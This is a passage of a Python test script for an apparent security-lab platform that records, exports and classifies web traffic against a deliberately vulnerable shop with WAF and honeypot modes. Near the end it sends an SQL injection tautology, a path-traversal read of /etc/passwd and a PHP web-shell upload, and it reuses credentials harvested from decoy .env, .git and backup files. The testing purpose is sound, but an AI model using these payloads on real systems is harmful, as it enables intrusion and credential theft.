import base64
import hashlib
import http.client
import io
import json
import os
import re
import socket
import ssl
import struct
import sys
import time
import zipfile
from concurrent.futures import ThreadPoolExecutor
from contextlib import closing
from urllib.parse import quote, urlencode
from uuid import uuid4

ORIGIN = "https://console:3000"
CONTEXT = ssl.create_default_context(cafile="/fixture/ca.crt")


def request(host, port, path, method="GET", payload=None, headers=None, timeout=5, content=None):
    if port == 8080:
        conn = http.client.HTTPConnection(host, port, timeout=timeout)
    else:
        conn = http.client.HTTPSConnection(host, port, timeout=timeout, context=CONTEXT)
    with closing(conn):
        conn.request(method, path, json.dumps(payload) if payload else content, headers or {})
        response = conn.getresponse()
        return response.status, {key.lower(): value for key, value in response.getheaders()}, response.read()


def login(username):
    for _ in range(3):
        status, headers, body = request(
            "console", 3443, "/api/v1/auth/login", "POST",
            {"username": username, "password": os.environ["FIXTURE_PASSWORD"] + username},
            {"Origin": ORIGIN, "Content-Type": "application/json"},
        )
        if status != 429:
            break
        time.sleep(13)
    assert status == 200, (status, body)
    cookie = headers["set-cookie"]
    assert all(flag in cookie for flag in ("__Host-agentscope=", "HttpOnly", "Secure", "SameSite=strict", "Path=/"))
    return {"Origin": ORIGIN, "Cookie": cookie.split(";")[0], "X-CSRF-Token": json.loads(body)["csrf_token"]}


def check_target():
    assert request("console", 3443, "/")[0] == 403
    spoofed = "f" * 32
    status, headers, body = request("ingress", 8080, "/products", headers={
        "X-Request-ID": spoofed, "X-Forwarded-For": "192.0.2.32", "Forwarded": "for=192.0.2.33",
    })
    assert status == 200 and "方眼ノート" in body.decode()
    request_id = headers["x-request-id"]
    assert re.fullmatch("[0-9a-f]{32}", request_id) and request_id != spoofed
    assert request("ingress", 8443, "/")[0] == 200
    assert request("ingress", 8443, "/api/v1/health")[0] == 404
    print(request_id)


def check_admin():
    status, headers, _ = request("ingress", 8443, "/")
    assert status == 403 and re.fullmatch("[0-9a-f]{32}", headers["x-request-id"])
    assert request("console", 3443, "/api/v1/health")[0] == 401
    path = "/api/v1/live/ee1c3f2a-0da4-4430-9333-60694e040469"
    ws = {"Connection": "Upgrade", "Upgrade": "websocket", "Sec-WebSocket-Version": "13",
          "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ==", "Origin": ORIGIN}
    assert request("console", 3443, path, headers=ws)[0] == 403
    viewer = login("viewer")
    assert request("console", 3443, path, headers={**ws, **viewer})[0] == 101
    assert request("console", 3443, "/api/v1/health", headers=viewer)[0] == 200
    api_schema = request("console", 3443, "/api/v1/openapi.json", headers=viewer)
    assert api_schema[0] == 200 and "/api/v1/health" in json.loads(api_schema[2])["paths"]
    assert request("console", 3443, "/api/v1/health/checks", "POST", headers=viewer)[0] == 403
    admin = login("admin")
    bad_origin = {**admin, "Origin": "https://another.test:3000"}
    bad_csrf = {**admin, "X-CSRF-Token": "invalid"}
    assert request("console", 3443, "/api/v1/health/checks", "POST", headers=bad_origin)[0] == 403
    assert request("console", 3443, path, headers={**ws, **bad_origin})[0] == 403
    assert request("console", 3443, "/api/v1/health/checks", "POST", headers=bad_csrf)[0] == 403
    response = request("console", 3443, "/api/v1/health/checks", "POST", headers=admin)
    assert response[0] == 200 and json.loads(response[2])["last_audited_check_at"]
    assert request("console", 3443, "/api/v1/auth/logout", "POST", headers=admin)[0] == 204
    assert request("console", 3443, "/api/v1/health", headers=admin)[0] == 401


def normal_requests(count):
    identifiers = []
    with closing(http.client.HTTPSConnection("ingress", 8443, timeout=5, context=CONTEXT)) as conn:
        for _ in range(count):
            conn.putrequest("GET", "/products?search=fixture-secret")
            conn.putheader("Cookie", "example=fixture-secret")
            conn.putheader("Accept", "text/html")
            conn.putheader("Accept", "text/plain")
            conn.endheaders()
            response = conn.getresponse()
            response.read()
            assert response.status == 200
            assert response.getheader("X-Lab-Trace") is None
            identifiers.append(response.getheader("X-Request-ID"))
    assert len(set(identifiers)) == count
    return identifiers


def collection():
    from websockets.sync.client import connect

    auth = login("admin")

    def invoke(path, *, method="GET", data=None, status=200, key=None, raw=False):
        headers = auth | {"Content-Type": "application/json", "Idempotency-Key": key or uuid4().hex}
        actual, _, body = request("console", 3443, "/api/v1" + path, method, data, headers)
        assert actual == status, (path, actual, body)
        return body if raw else json.loads(body)

    def await_job(job_id):
        deadline = time.monotonic() + 45
        while time.monotonic() < deadline:
            job = invoke(f"/jobs/{job_id}")
            if job["state"] not in ("queued", "running"):
                assert job["state"] == "succeeded", job
                return job
            time.sleep(0.2)
        raise AssertionError(f"job {job_id} did not finish")

    def open_live(after_seq):
        return connect(
            f"wss://console:3443/api/v1/live/{session_id}?after_seq={after_seq}", ssl=CONTEXT,
            origin=ORIGIN, additional_headers={"Cookie": auth["Cookie"]}, proxy=None, open_timeout=5,
        )

    def wait_for_events(connection, minimum_seq):
        found = []
        while not found or found[-1]["seq"] < minimum_seq:
            message = json.loads(connection.recv(timeout=20))
            found.extend(message.get("events", []))
        return found

    draft_key = uuid4().hex
    draft = invoke("/sessions", method="POST", data={"seed": 1234}, status=201, key=draft_key)
    assert invoke("/sessions", method="POST", data={"seed": 1234}, status=201, key=draft_key) == draft
    invoke("/sessions", method="POST", data={"seed": 1235}, status=409, key=draft_key)
    session_id = draft["id"]
    started = invoke(f"/sessions/{session_id}/start", method="POST")
    assert started["state"] == "RUNNING"
    with open_live(0) as socket:
        assert json.loads(socket.recv(timeout=5))["type"] == "ready"
        first_ids = normal_requests(24)
        first = wait_for_events(socket, 24)
    second_ids = normal_requests(976)
    with open_live(first[-1]["seq"]) as socket:
        second = wait_for_events(socket, 1000)
    events = first + second
    assert [event["seq"] for event in events] == list(range(1, 1001))
    assert {event["request_id"] for event in events} == set(first_ids + second_ids)
    detail = events[0]["data"]["details"]
    assert detail["availability"] == "observed" and detail["query_present"]
    assert [value for name, value in detail["request_headers"] if name == "Accept"] == ["text/html", "text/plain"]
    assert ["Cookie", "example=fixture-secret"] in detail["request_headers"] and detail["uri"] == "/products?search=fixture-secret"
    shown = invoke(f"/requests/{events[0]['request_id']}")["exchange"]
    assert "</html>" in shown["response_body"] and shown["response_body_encoding"] == "utf-8" and shown["request_body"] is None
    assert detail["application_to_response_us"] >= 0

    stop_path = f"/sessions/{session_id}/stop"
    stop_key = uuid4().hex
    stopping = invoke(stop_path, method="POST", status=202, key=stop_key)
    assert invoke(stop_path, method="POST", status=202, key=stop_key)["job_id"] == stopping["job_id"]
    await_job(stopping["job_id"])
    closed = invoke(f"/sessions/{session_id}")
    assert closed["state"] == "SEALED"
    assert closed["quality"]["admitted"] == closed["quality"]["saved"] == 1000
    assert closed["quality"]["pending"] == 0
    _outside_id = normal_requests(1)[0]
    assert invoke(f"/sessions/{session_id}/events?after_seq=1000")["events"] == []
    listing = f"/sessions/{session_id}/transactions"
    paged, before = [], ""
    while True:
        page = invoke(f"{listing}?limit=400{before}")
        paged += page["transactions"]
        assert page["matched"] == 1000
        if not page["more"]:
            break
        before = f"&before_seq={paged[-1]['seq']}"
    assert [row["seq"] for row in paged] == list(range(1000, 0, -1))
    assert invoke(f"{listing}?term={first_ids[0]}")["transactions"][0]["request_id"] == first_ids[0]
    assert invoke(f"{listing}?term=GET%20/PROD&status=2&path_class=known")["matched"] == 1000
    for empty in ("term=no-such-route", "status=404", "path_class=secret_file", "attack_input=true"):
        assert invoke(f"{listing}?{empty}")["matched"] == 0, empty
    for format in ("zip", "jsonl", "csv"):
        export = invoke("/exports", method="POST", data={"session_id": session_id, "format": format}, status=202)
        job = await_job(export["job_id"])
        artifact = invoke(job["download"].removeprefix("/api/v1"), raw=True)
        assert format == "zip" or b"fixture-secret" in artifact
        if format == "zip":
            with zipfile.ZipFile(io.BytesIO(artifact)) as archive:
                transactions = archive.read(f"{session_id}/http/transactions.jsonl")
                assert transactions.count(b"example=fixture-secret") == 1000
                assert {json.loads(line)["request_id"] for line in transactions.splitlines()} == set(first_ids + second_ids)
        else:
            assert len(artifact.splitlines()) == (1001 if format == "csv" else 1000)
    child = invoke(f"/sessions/{session_id}/repeat", method="POST", status=201)
    assert child["seed"] == started["seed"] and child["parent_id"] == session_id and child["state"] == "RUNNING"
    assert invoke(f"/sessions/{child['id']}/events")["events"] == []
    await_job(invoke(f"/sessions/{child['id']}/stop", method="POST", status=202)["job_id"])
    invoke("/environments/default/reset", method="POST", data={"scope": "target"})
    interrupted = invoke("/sessions", method="POST", data={"seed": 1236}, status=201)
    invoke(f"/sessions/{interrupted['id']}/start", method="POST")
    print(json.dumps({"sealed": session_id, "interrupted": interrupted["id"]}))


def http2_requests():
    # The fixture sends two benign requests on one TLS connection. Literal static-table
    # fields avoid an extra HTTP/2 dependency in the runtime image.
    def frame(kind, flags, stream, payload=b""):
        return len(payload).to_bytes(3, "big") + bytes((kind, flags)) + stream.to_bytes(4, "big") + payload

    tls = ssl.create_default_context(cafile="/fixture/ca.crt")
    tls.set_alpn_protocols(["h2"])
    with socket.create_connection(("ingress", 8443), 10) as raw, tls.wrap_socket(raw, server_hostname="ingress") as conn:
        assert conn.selected_alpn_protocol() == "h2"
        path = b"/products"
        authority = b"ingress"
        headers = b"\x82\x87\x04" + bytes([len(path)]) + path + b"\x01" + bytes([len(authority)]) + authority
        conn.sendall(b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n" + frame(4, 0, 0))
        conn.sendall(frame(1, 5, 1, headers) + frame(1, 5, 3, headers))
        done = set()
        with conn.makefile("rb") as stream:
            while done != {1, 3}:
                header = stream.read(9)
                assert len(header) == 9, "unexpected EOF"
                length, kind, flags = int.from_bytes(header[:3], "big"), header[3], header[4]
                stream_id = int.from_bytes(header[5:], "big") & 0x7fffffff
                assert len(stream.read(length)) == length
                if kind == 4 and not flags & 1:
                    conn.sendall(frame(4, 1, 0))
                if kind in (0, 1) and flags & 1:
                    done.add(stream_id)


def packets():
    import pyarrow.parquet as parquet

    auth = login("admin")

    def invoke(path, *, method="GET", data=None, expected=200, headers=auth, raw=False):
        options = headers | {"Content-Type": "application/json", "Idempotency-Key": uuid4().hex}
        status, _, body = request("console", 3443, "/api/v1" + path, method, data, options)
        assert status == expected, (path, status, body[:1000])
        return body if raw else json.loads(body)

    def finished(job_id):
        limit = time.monotonic() + 110
        while time.monotonic() < limit:
            row = invoke(f"/jobs/{job_id}")
            if row["state"] not in ("queued", "running"):
                assert row["state"] == "succeeded", row
                return row
            time.sleep(0.2)
        raise AssertionError(f"unfinished job {job_id}")

    capture = {
        "enabled": True, "client": os.environ["FIXTURE_PEER"], "interface": "any", "ports": [8080, 8443],
        "segment_seconds": 2, "segment_mib": 1, "max_mib": 4, "minimum_free_mib": 16,
    }
    invoke("/sessions", method="POST", data={"capture": capture | {"client": "192.0.2.100"}}, expected=422)
    draft = invoke("/sessions", method="POST", data={"capture": capture}, expected=201)
    assert draft["configuration"]["capture"]["client"] == os.environ["FIXTURE_PEER"]
    session = draft["id"]
    base = f"/sessions/{session}"
    started = invoke(base + "/start", method="POST")
    assert started["quality"]["packet_capture"]["state"] == "recording", started["quality"]
    plain = []
    with closing(http.client.HTTPConnection("ingress", 8080, timeout=10)) as conn:
        for pause in (0, 2.2, 0):
            time.sleep(pause)
            conn.request("GET", "/products?search=pcap-fixture-secret", headers={
                "Cookie": "sample=pcap-fixture-secret", "X-Request-ID": "f" * 32,
            })
            response = conn.getresponse()
            assert response.status == 200
            response.read()
            plain.append(response.getheader("X-Request-ID"))
    secure = normal_requests(1)
    http2_requests()
    stopped = invoke(base + "/stop", method="POST", expected=202)
    finished(stopped["job_id"])
    closed = invoke(base)
    assert closed["state"] == "SEALED" and closed["quality"]["saved"] == 6, closed
    quality = closed["quality"]["packet_capture"]
    assert quality["index_state"] == "indexed", quality
    assert quality["file_count"] >= 2, quality
    assert quality["correlation"] == {"exact": 3, "candidate": 0, "connection_only": 3, "unmatched": 0}, quality
    connections = invoke(base + "/network")
    assert connections["total_connections"] >= 3 and len(connections["files"]) >= 2
    assert os.environ["FIXTURE_PEER"] in {row["source"] for row in invoke(base + "/network/frames")["frames"]}
    assert os.environ["FIXTURE_PEER"] in {row["client"] for row in connections["connections"]}
    first = invoke(f"/requests/{plain[0]}")
    assert first["frame_availability"] == "exact" and {row["role"] for row in first["frames"]} == {"request", "response"}
    tls = invoke(f"/requests/{secure[0]}")
    assert tls["frame_availability"] == "connection_only" and tls["reason"] == "encrypted_payload"
    reference = first["frames"][0]
    frame = invoke(base + f"/network/files/{reference['file_id']}/frames/{reference['frame']}")
    assert frame["number"] == reference["merged_frame"]
    invoke(base + "/network/extract", method="POST", expected=422, data={"mode": "request", "request_id": plain[0]})
    viewer = login("viewer")
    invoke(base + "/network/extract", method="POST", expected=403, headers=viewer,
           data={"mode": "request", "request_id": plain[0], "confirm_raw": True})
    for selector in (
        {"mode": "request", "request_id": plain[0]}, {"mode": "around_request", "request_id": plain[0]},
        {"mode": "stream", "stream": first["stream"]},
        {"mode": "range", "start": started["started_at"], "end": closed["ended_at"]},
    ):
        archive = invoke(base + "/network/extract", method="POST", data=selector | {"confirm_raw": True}, raw=True)
        with zipfile.ZipFile(io.BytesIO(archive)) as extracted:
            frame_map = json.loads(extracted.read("frame-map.json"))["files"]
            assert frame_map and all(
                extracted.read(file["output_name"]).startswith(b"\x0a\x0d\x0d\x0a")
                and len(file["original_frames"]) == len(file["output_frames"]) for file in frame_map
            )
    for kind in ("har", "parquet", "zip"):
        job = finished(invoke("/exports", method="POST", data={"session_id": session, "format": kind}, expected=202)["job_id"])
        artifact = invoke(job["download"].removeprefix("/api/v1"), raw=True)
        if kind == "har":
            entries = json.loads(artifact)["log"]["entries"]
            assert len(entries) == 6 and any(row["_packetConfidence"] == "connection_only" for row in entries)
            assert sum(row["request"]["url"].endswith("/products?search=pcap-fixture-secret") for row in entries) == 3
            assert any({"name": "sample", "value": "pcap-fixture-secret"} in row["request"]["cookies"] for row in entries)
            assert all("</html>" in row["response"]["content"]["text"] for row in entries)
        elif kind == "parquet":
            records = parquet.read_table(io.BytesIO(artifact)).to_pylist()
            assert len(records) == 6 and any(record["frame_confidence"] == "exact" for record in records)
            assert sum("pcap-fixture-secret" in record["uri"] for record in records) == 3 and all(record["response_body"] for record in records)
        else:
            with zipfile.ZipFile(io.BytesIO(artifact)) as exported:
                assert all(not name.endswith(".pcapng") for name in exported.namelist())
                table = parquet.read_table(io.BytesIO(exported.read(f"{session}/network/connections.parquet")))
                assert table.num_rows >= 3
    replayed = invoke(base + "/replay")["events"]
    assert len(replayed) == 6
    assert all(row["verdict"]["activity"] and row["data"]["place"] for row in replayed if row["kind"] == "http.completed"), replayed

    # A copy that is deleted again, so the browser check keeps its own session.
    removed = invoke("/sessions", method="POST", data={"capture": capture}, expected=201)["id"]
    invoke(f"/sessions/{removed}", method="DELETE", expected=422, data={"confirm_id": session})
    invoke(f"/sessions/{removed}/start", method="POST")
    normal_requests(2)
    invoke(f"/sessions/{removed}", method="DELETE", expected=409, data={"confirm_id": removed})
    finished(invoke(f"/sessions/{removed}/stop", method="POST", expected=202)["job_id"])
    finished(invoke("/exports", method="POST", data={"session_id": removed, "format": "zip"}, expected=202)["job_id"])
    counted = invoke(f"/sessions/{removed}/deletion")
    assert counted["transactions"] == 2 and counted["exports"] == 1, counted
    invoke(f"/sessions/{removed}", method="DELETE", expected=403, headers=viewer, data={"confirm_id": removed})
    invoke(f"/sessions/{removed}", method="DELETE", data={"confirm_id": removed})
    invoke(f"/sessions/{removed}", expected=404)
    invoke(f"/sessions/{removed}/deletion", expected=404)
    assert invoke(base)["quality"]["saved"] == 6

    missing = invoke("/sessions", method="POST", data={"capture": capture | {"interface": "no-such-nic"}}, expected=201)
    unavailable = invoke(f"/sessions/{missing['id']}/start", method="POST")
    assert unavailable["quality"]["packet_capture"]["state"] == "unavailable", unavailable
    normal_requests(1)
    finished(invoke(f"/sessions/{missing['id']}/stop", method="POST", expected=202)["job_id"])
    unavailable = invoke(f"/sessions/{missing['id']}")
    assert unavailable["state"] == "SEALED" and unavailable["quality"]["http_quality"] == "usable"
    assert unavailable["quality"]["packet_quality"] == "unavailable"
    print(json.dumps({"session": session, "request": plain[0], "compare": missing["id"], "removed": removed}))


def education():
    user = login("admin")
    viewer = login("viewer")

    def check(path, method="GET", data=None, expected=200, headers=user):
        reply = request("console", 3443, "/api/v1" + path, method, data, headers | {
            "Content-Type": "application/json", "Idempotency-Key": uuid4().hex,
        })
        assert reply[0] == expected, (path, reply[0], reply[2][:1000])
        return json.loads(reply[2])

    def active():
        return check("/environments/default/config")

    def preset(name):
        before = active()["rev"]
        data = check("/environments/default/config", "PATCH", {"expected_rev": before, "preset": name, "reason": "T06"})
        assert data["outcome"] == "applied", data
        assert active()["ingress_rev"] == data["rev"]
        return data["rev"]

    def sample(expected_status):
        status, headers, _ = request("ingress", 8080, "/search?exercise=training")
        assert status == expected_status, (status, expected_status)
        assert re.fullmatch("[a-f0-9]{32}", headers["x-lab-response-id"])
        return headers["x-request-id"]

    before = active()["rev"]
    check("/environments/default/config", "PATCH", {"expected_rev": before, "defense": {"paranoia": 9}}, expected=422)
    check("/environments/default/config", "PATCH", {"expected_rev": before, "preset": "E03"}, expected=403, headers=viewer)
    assert active()["rev"] == before
    detection = preset("E02")
    session = check("/sessions", "POST", {"seed": 4}, 201)["id"]
    base = f"/sessions/{session}"
    check(base + "/start", "POST")
    detected = sample(200)
    blocking = preset("E03")
    blocked = sample(403)
    protected_version = preset("E08")
    protected = sample(200)
    deception_version = preset("E07")
    faked = sample(200)
    for route in ("/login", "/reviews", "/orders", "/profile", "/images", "/preview", "/invoices", "/debug", "/gift", "/", "/products/notebook", "/about"):
        response, _, body = request("ingress", 8080, route)
        assert response == 200 and "栞文具店" in body.decode(), route
    assert request("ingress", 8080, "/admin")[0] == 403
    check("/environments/default/config", "PATCH", {
        "expected_rev": deception_version, "normal": {"level": "custom", "rate_per_minute": 120, "scenarios": ["browser"]},
    })
    deadline = time.monotonic() + 20
    while time.monotonic() < deadline:
        status = check(base + "/lessons")
        if status["normal"]["completed"]:
            break
        time.sleep(.3)
    else:
        raise AssertionError("real-browser normal traffic did not arrive")
    stopping = check(base + "/stop", "POST", expected=202)
    for _ in range(60):
        if check(f"/jobs/{stopping['job_id']}")["state"] == "succeeded":
            break
        time.sleep(.2)
    else:
        raise AssertionError("education session did not stop")
    assert check(base)["state"] == "SEALED"
    detections = check(f"/requests/{detected}")["internal_events"]
    assert any(row["kind"] == "waf.decision" and row["data"]["action"] == "match" and row["config_rev"] == detection
               for row in detections), detections
    assert any(row["kind"] == "application.lesson_effect" and row["data"]["confirmed"] for row in detections)
    blocked_events = check(f"/requests/{blocked}")["internal_events"]
    assert len(blocked_events) == 1 and blocked_events[0]["data"]["action"] == "block" and blocked_events[0]["config_rev"] == blocking, blocked_events
    defended = check(f"/requests/{protected}")["internal_events"]
    assert any(row["data"].get("decision") == "protected" and row["config_rev"] == protected_version
               for row in defended), defended
    fake_events = check(f"/requests/{faked}")["internal_events"]
    assert any(row["source"] == "honeypot" and not row["data"]["confirmed"] for row in fake_events), fake_events
    aggregate = check(base + "/lessons")
    search = next(item for item in aggregate["lessons"] if item["lesson"] == "search")
    assert search["exercise"] == {"requests": 4, "blocked": 1, "impact_count": 1}, search
    assert search["impact_count"] == search["blocked"] == 0 and search["stage"] == "UNVISITED", search
    for path, shown in (("/search?q=%27%20OR%201%3D1--", "未公開ノート"), ("/search?q=%27", "未公開ノート"), ("/orders?id=1", "注文 A-102")):
        assert shown in request("ingress", 8080, path)[2].decode(), path  # A simulated success looks like the attack worked.
    page = request("ingress", 8080, "/search")[2].decode()
    assert "exercise" not in page and "SQL" not in page and not any(word in page for word in ("教材", "やられ", "弱点")), page
    assert aggregate["normal"]["total"] > 0
    observed = real_inputs(check, preset, viewer)
    print(json.dumps({"session": session, "example": detected, "observed": observed, "decoys": DECOY_SESSION}))


def decoy_files(check, preset):
    """A credential read from a decoy is followed to every place it is tried, also in a later experiment."""
    def send(path, method="GET", headers=None, body=None):
        with closing(http.client.HTTPConnection("ingress", 8080, timeout=8)) as conn:
            conn.request(method, path, body, headers or {})
            response = conn.getresponse()
            return response.status, response.getheader("X-Request-ID"), response.read().decode(), response.getheader("Location")

    form = {"Content-Type": "application/x-www-form-urlencoded"}

    def experiment(run):
        session = check("/sessions", "POST", {"seed": 6}, 201)["id"]
        check(f"/sessions/{session}/start", "POST")
        result = run()
        job = check(f"/sessions/{session}/stop", "POST", expected=202)["job_id"]
        for _ in range(100):
            if check(f"/jobs/{job}")["state"] == "succeeded":
                return session, result
            time.sleep(.2)
        raise AssertionError("decoy session did not stop")

    preset("E02")
    assert send("/.env")[0] == send("/wp-admin/")[0] == send("/robots.txt")[0] == send("/wp-login.php", "POST", form, "log=a")[0] == 404
    assert send("/.env", "HEAD")[0] == send("/.env", "POST", form, "a=1")[0] == send("/backup.sql", "DELETE")[0] == 404
    check("/environments/default/config", "PATCH", {
        "expected_rev": check("/environments/default/config")["rev"], "deception": {"decoy_files": True}})

    def first():
        env = send("/.env")
        password, key = (re.search(rf"^{name}=(\w{{20}})$", env[2], re.M)[1] for name in ("ADMIN_PASSWORD", "ADMIN_API_KEY"))
        assert send("/.env", "HEAD")[::2] == (200, "") and send("/.env")[2] == env[2] and send("/robots.txt")[0] == 200
        cloned = re.search(r"deploy:(\w{20})@", send("/.git/config")[2])[1]
        dump = re.search(r"'shop_admin', '(\w{20})'", send("/backup.sql")[2])[1]
        assert len({password, key, cloned, dump}) == 4
        assert send("/wp-admin/")[::3] == (302, "/wp-login.php?redirect_to=%2Fwp-admin%2F")
        assert "ダッシュボード" not in send("/wp-login.php", "POST", form, urlencode({"log": "admin", "pwd": "x" * 20}))[2]
        assert send("/api/admin/orders")[0] == send("/api/admin/orders", headers={"Authorization": "Bearer " + "x" * 20})[0] == 401
        uses = [
            send("/login", "POST", form, urlencode({"username": "shop_admin", "password": password})),
            send("/api/admin/orders", headers={"Authorization": f"Bearer {key}"}),
            send("/wp-login.php", "POST", form, urlencode({"log": "shop_admin", "pwd": dump})),
            send("/api/v1/session", "POST", {"Content-Type": "application/json"}, json.dumps({"password": password})),
            send("/products", headers={"Authorization": "Basic " + base64.b64encode(f"deploy:{cloned}".encode()).decode()}),
            send("/search?q=" + password),
        ]
        assert "shop_admin" in uses[0][2] and '"total":4' in uses[1][2] and uses[2][::3] == (302, "/wp-admin/") and uses[3][0] == 404
        return env[1], [use[1] for use in uses], (password, key, cloned, dump)

    session, (source, uses, values) = experiment(first)
    for request_id, (decoy, kind, where) in zip(uses, (
        ("env", "password", "body"), ("env", "api_key", "header"), ("backup", "password", "body"), ("env", "password", "body"),
        ("git", "password", "header"), ("env", "password", "query"),
    )):
        rows = check(f"/requests/{request_id}")["internal_events"]
        found = [row["data"] for row in rows if row["kind"] == "honeypot.credential"]
        assert len(found) == 1 and (found[0]["decoy"], found[0]["credential"], found[0]["where"]) == (decoy, kind, where), rows
        assert found[0]["same_experiment"] and (decoy != "env" or found[0]["issued_request"] == source), found
    whole = check(f"/sessions/{session}/overview")
    decoys = {item["decoy"]: item for item in whole["decoys"]}
    assert (decoys["env"]["contacts"], decoys["env"]["uses"], decoys["env"]["carried_over"]) == (3, 4, 0), decoys
    assert decoys["git"]["uses"] == decoys["backup"]["uses"] == 1 and decoys["env"]["first_use_request"] == uses[0]
    assert sum(whole["activity"]["lanes"]["credential"]) == 6
    events = check(f"/research/timeline/{session}?source=honeypot&limit=1500")["events"]
    assert not any(value in json.dumps(events) for value in values)
    login_events = check(f"/requests/{uses[0]}")["internal_events"]
    assert any(row["data"].get("technique") == "decoy_credential" for row in login_events), login_events

    def second():
        assert values[0] not in send("/.env")[2]
        return send("/login", "POST", form, urlencode({"username": "shop_admin", "password": values[0]}))[1]

    def third():
        def visit(path, cookie, method="GET", body=None):
            with closing(http.client.HTTPConnection("ingress", 8080, timeout=8)) as conn:
                conn.request(method, path, body, {"Cookie": cookie} | (form if body else {}))
                response = conn.getresponse()
                return response.status, response.getheader("X-Request-ID"), response.read().decode(), response.getheader("Set-Cookie")

        password = re.search(r"^ADMIN_PASSWORD=(\w{20})$", send("/.env")[2], re.M)[1]
        assert "shop_admin" not in visit("/admin", "staff_session=" + password)[2]  # A password is no session.
        staff = visit("/login", "a=b", "POST", urlencode({"login": "shop_admin", "password": password}))[3].split(";")[0]
        blog = visit("/wp-login.php", "a=b", "POST", urlencode({"log": "shop_admin", "pwd": password}))[3].split(";")[0]
        opened = [visit("/admin", staff), visit("/api/admin/orders?status=packing&limit=1", staff), visit("/wp-admin/users.php", blog)]
        assert "shop_admin" in opened[0][2] and "counter" in opened[2][2]
        assert json.loads(opened[1][2])["total"] == 2 and len(json.loads(opened[1][2])["orders"]) == 1
        assert visit("/api/admin/customers", blog)[0] == 401 and visit("/wp-admin/", staff)[0] == 302
        assert json.loads(visit("/api/admin/orders/a-102", staff)[2])["customer_id"] == "C-02"
        assert visit("/api/admin/orders/none", staff)[0] == 404 and visit("/api/admin/", staff)[0] == 200
        listed = visit("/api/admin/users", staff)
        key = json.loads(listed[2])["users"][2]["api_key"]
        reused = send("/api/admin/customers", headers={"X-Api-Key": key})
        tampered = visit("/cart", staff, "POST", "quantity=-1")
        plain = visit("/search?q=a", staff)
        return [row[1] for row in opened], listed[1], reused[1], tampered[1], plain[1]

    chained, (opened, listed, reused, tampered, plain) = experiment(third)
    def used(identifier):
        return [row["data"] for row in check(f"/requests/{identifier}")["internal_events"] if row["kind"] == "honeypot.credential"]
    for identifier in opened:
        assert [(row["decoy"], row["credential"]) for row in used(identifier)] == [("env", "session")], used(identifier)
    assert used(reused)[0]["decoy"] == "admin_api" and used(reused)[0]["issued_request"] == listed, used(reused)
    assert not used(plain) and not used(tampered)  # The cookie counts only where it opens something.
    verdict = {row["request_id"]: row["verdict"] for row in check(f"/sessions/{chained}/transactions?limit=500")["transactions"]}
    assert verdict[tampered]["activity"] == "attack" and verdict[tampered]["inputs"] == ["amount"], verdict[tampered]
    assert verdict[plain]["activity"] == "browse" and verdict[opened[0]]["activity"] == "credential"

    later, carried = experiment(second)
    data = next(row["data"] for row in check(f"/requests/{carried}")["internal_events"] if row["kind"] == "honeypot.credential")
    assert not data["same_experiment"] and data["issued_request"] == source, data
    assert check(f"/sessions/{later}/overview")["decoys"][0]["carried_over"] == 1
    global DECOY_SESSION
    DECOY_SESSION = session


def whole_exchanges(check, preset):
    """Bodies of any size and content are kept, and a client that hangs up early does not leave the session incomplete."""
    preset("E02")
    session = check("/sessions", "POST", {"seed": 7}, 201)["id"]
    check(f"/sessions/{session}/start", "POST")
    bodies = [bytes(range(256)) * 16, os.urandom(900_000), "本文".encode() * 100]
    kept = []
    for body in bodies:
        _, headers, reply = request("ingress", 8080, "/reviews", "POST", None, {"Content-Type": "application/octet-stream"}, content=body)
        kept.append((headers["x-request-id"], body, reply))
    for number in range(150):
        with socket.create_connection(("ingress", 8080), timeout=5) as conn:
            conn.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))  # Closing sends a reset.
            conn.sendall(f"GET /hang-up/{number}?q=1 HTTP/1.1\r\nHost: ingress\r\n\r\n".encode())
            time.sleep(.0002 * (number % 15))
    time.sleep(1)
    job = check(f"/sessions/{session}/stop", "POST", expected=202)["job_id"]
    for _ in range(150):
        if check(f"/jobs/{job}")["state"] == "succeeded":
            break
        time.sleep(.2)
    state = next(row for row in check("/sessions") if row["id"] == session)
    assert state["state"] == "SEALED", state
    lost = check(f"/sessions/{session}/transactions?term=hang-up&status=499&limit=500")
    assert lost["matched"] > 0, "no request was cut during the experiment"
    print("cut requests recorded:", lost["matched"], file=sys.stderr)
    for identifier, body, reply in kept:
        found = check(f"/requests/{identifier}")["exchange"]
        for name, value in (("request_body", body), ("response_body", reply)):
            text = found[name] or ""
            stored = base64.b64decode(text) if found[f"{name}_encoding"] == "base64" else text.encode()
            assert stored == value, (name, len(stored), len(value))


def real_inputs(check, preset, viewer):
    """Attack input a client would really send, not the fixed exercise value."""
    def send(path, method="GET", form=None, cookie=None):
        with closing(http.client.HTTPConnection("ingress", 8080, timeout=8)) as conn:
            headers = {"User-Agent": "python-requests/2.32 fixture-agent-secret"} | ({"Cookie": cookie} if cookie else {})
            if form is not None:
                headers["Content-Type"] = "application/x-www-form-urlencoded"
            conn.request(method, path, urlencode(form) if form is not None else None, headers)
            response = conn.getresponse()
            return response.status, response.getheader("X-Request-ID"), response.read().decode(), response.getheader("Set-Cookie")

    def upload_file(csrf, cookie):
        boundary = "----agentscope-fixture-boundary"
        body = (f"--{boundary}\r\nContent-Disposition: form-data; name=\"csrf\"\r\n\r\n{csrf}\r\n"
                f"--{boundary}\r\nContent-Disposition: form-data; name=\"image\"; filename=\"photo.jpg.php\"\r\n"
                "Content-Type: image/jpeg\r\n\r\n<?php echo shell_exec($_GET['cmd']); ?>\r\n"
                f"--{boundary}--\r\n").encode()
        with closing(http.client.HTTPConnection("ingress", 8080, timeout=8)) as conn:
            conn.request("POST", "/images", body, {"Cookie": cookie, "Content-Type": f"multipart/form-data; boundary={boundary}",
                                                     "User-Agent": "python-requests/2.32 fixture-agent-secret"})
            response = conn.getresponse()
            return response.status, response.getheader("X-Request-ID"), response.read().decode()

    decoy_files(check, preset)
    whole_exchanges(check, preset)
    preset("E02")
    session = check("/sessions", "POST", {"seed": 5}, 201)["id"]
    check(f"/sessions/{session}/start", "POST")
    tautology = "/search?q=" + quote("' OR 1=1-- fixture-query-secret")
    injected = send(tautology)
    assert injected[0] == 200 and "未公開ノート" in injected[2]
    broken = send("/search?q=" + quote("'"))
    assert broken[0] == 500
    ordinary = send("/search?q=" + quote("ノート"))
    escaped = send("/invoices?file=..%2F..%2F..%2Fetc%2Fpasswd")
    assert "/usr/sbin/nologin" in escaped[2]
